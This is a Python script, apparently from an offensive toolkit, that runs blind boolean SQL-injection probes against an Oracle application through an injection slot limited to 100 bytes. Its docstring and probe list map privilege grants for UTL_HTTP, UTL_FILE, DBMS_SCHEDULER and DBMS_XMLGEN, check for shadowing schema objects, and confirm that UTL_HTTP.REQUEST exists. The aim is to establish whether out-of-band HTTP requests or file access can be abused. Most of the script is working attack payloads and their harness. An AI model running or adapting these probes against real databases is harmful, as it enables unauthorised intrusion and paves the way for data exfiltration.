"""Решающая батарея: кому и с каким правом выдан пакет (F-14).

Что уже установлено:
  * `ALL_TAB_PRIVS` отвечает «да» на `GRANTEE='PUBLIC' AND TABLE_NAME='UTL_HTTP'`
    и на `TABLE_NAME='UTL_HTTP' AND PRIVILEGE='EXECUTE'` — но это две разные
    строки, и их нельзя склеить: условие с тремя предикатами не помещается
    в лимит поля 100 B.
  * `USER_TAB_PRIVS` на `UTL_HTTP` отвечает «нет» — он и не показывает гранты
    роли PUBLIC, поэтому прежний вывод отчёта «EXECUTE не выдан» стоял на
    негодном методе.
  * Вызовы `DBMS_UTILITY`, `DBMS_RANDOM`, `UTL_RAW` из слота инъекции
    работают, а вызовы `UTL_HTTP` — нет. Значит либо у `UTL_HTTP` нет
    `EXECUTE` у `PUBLIC`, либо в схеме приложения лежит свой объект с тем же
    именем и вызов уходит в него.

Развязывается это подсчётом строк в `ALL_TAB_PRIVS`: если для пакета есть
ровно одна строка, и она одновременно «PUBLIC» и «EXECUTE», то грант доказан.
Плюс проверяется, нет ли в схеме приложения собственных объектов `UTL_HTTP`
и `UTL_FILE` (тогда вызов разрешается в них, а не в `SYS`).

Длина условий подобрана так, чтобы поместиться в лимит поля: EXISTS
заменён на подсчёт строк через `COUNT(*)`, а `EXISTS(SELECT 1 FROM X)` —
на `1=(SELECT COUNT(*) FROM X)`.

Запуск: python3 tools/grp/dict_proof.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'dict_proof.json')

PROBES = [
    # --- кто и с каким правом владеет пакетом -----------------------------
    ('UTL_HTTP: строк в ALL_TAB_PRIVS всего',
     "(SELECT COUNT(*) FROM ALL_TAB_PRIVS WHERE TABLE_NAME='UTL_HTTP')=1"),
    ('UTL_HTTP: строк у PUBLIC',
     "(SELECT COUNT(*) FROM ALL_TAB_PRIVS WHERE TABLE_NAME='UTL_HTTP' AND GRANTEE='PUBLIC')!=0"),
    ('UTL_HTTP: строк с правом EXECUTE',
     "(SELECT COUNT(*) FROM ALL_TAB_PRIVS WHERE TABLE_NAME='UTL_HTTP' AND PRIVILEGE='EXECUTE')!=0"),
    ('UTL_FILE: строк в ALL_TAB_PRIVS всего',
     "(SELECT COUNT(*) FROM ALL_TAB_PRIVS WHERE TABLE_NAME='UTL_FILE')=1"),
    ('UTL_FILE: строк у PUBLIC',
     "(SELECT COUNT(*) FROM ALL_TAB_PRIVS WHERE TABLE_NAME='UTL_FILE' AND GRANTEE='PUBLIC')!=0"),
    ('UTL_FILE: строк с правом EXECUTE',
     "(SELECT COUNT(*) FROM ALL_TAB_PRIVS WHERE TABLE_NAME='UTL_FILE' AND PRIVILEGE='EXECUTE')!=0"),
    ('DBMS_SCHEDULER: строк у PUBLIC',
     "(SELECT COUNT(*) FROM ALL_TAB_PRIVS WHERE TABLE_NAME='DBMS_SCHEDULER' AND GRANTEE='PUBLIC')!=0"),
    ('DBMS_XMLGEN: строк у PUBLIC',
     "(SELECT COUNT(*) FROM ALL_TAB_PRIVS WHERE TABLE_NAME='DBMS_XMLGEN' AND GRANTEE='PUBLIC')!=0"),
    # контроль: у DBMS_UTILITY грант тоже у PUBLIC — значит механизм виден
    ('контроль DBMS_UTILITY: строк у PUBLIC',
     "(SELECT COUNT(*) FROM ALL_TAB_PRIVS WHERE TABLE_NAME='DBMS_UTILITY' AND GRANTEE='PUBLIC')!=0"),
    # --- нет ли в схеме приложения своих UTL_HTTP / UTL_FILE --------------
    ('в схеме есть объект UTL_HTTP',
     "EXISTS(SELECT 1 FROM USER_OBJECTS WHERE OBJECT_NAME='UTL_HTTP')"),
    ('в схеме есть объект UTL_FILE',
     "EXISTS(SELECT 1 FROM USER_OBJECTS WHERE OBJECT_NAME='UTL_FILE')"),
    ('в схеме есть исходник пакета UTL_HTTP',
     "EXISTS(SELECT 1 FROM USER_SOURCE WHERE NAME='UTL_HTTP' AND TYPE='PACKAGE')"),
    # --- какие подпрограммы есть у пакета ---------------------------------
    ('ALL_ARGUMENTS: у UTL_HTTP есть REQUEST',
     "(SELECT COUNT(*) FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='UTL_HTTP' AND PROCEDURE_NAME='REQUEST')!=0"),
    ('ALL_ARGUMENTS: у UTL_HTTP есть URLENCODE',
     "(SELECT COUNT(*) FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='UTL_HTTP' AND PROCEDURE_NAME='URLENCODE')!=0"),
    ('ALL_ARGUMENTS: у UTL_HTTP есть BODY_HEX_TO_STRING',
     "(SELECT COUNT(*) FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='UTL_HTTP' AND PROCEDURE_NAME='BODY_HEX_TO_STRING')!=0"),
    ('контроль ALL_ARGUMENTS: у DBMS_UTILITY есть GET_HASH_VALUE',
     "(SELECT COUNT(*) FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='DBMS_UTILITY' AND PROCEDURE_NAME='GET_HASH_VALUE')!=0"),
]


def probe(cond):
    size = len(cond.encode('utf-8'))
    if size > LIMIT:
        log('  условие не помещается (%d б): %s' % (size, cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  ошибка: %s' % str(exc)[:60])
        return None


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('OWNER в этом контексте не читается (разрешается в колонку '
                 'внешнего запроса приложения), поэтому ownership не проверяется; '
                 'сопоставление по TABLE_NAME.'),
        'probes': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    def run(item):
        title, cond = item
        return title, probe(cond)

    with ThreadPoolExecutor(max_workers=3) as pool:
        for title, value in pool.map(run, PROBES):
            state['probes'].append({'probe': title, 'result': value})
            log('%-58s %s' % (title, {True: 'да', False: 'нет', None: '?'}[value]))
            save()
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
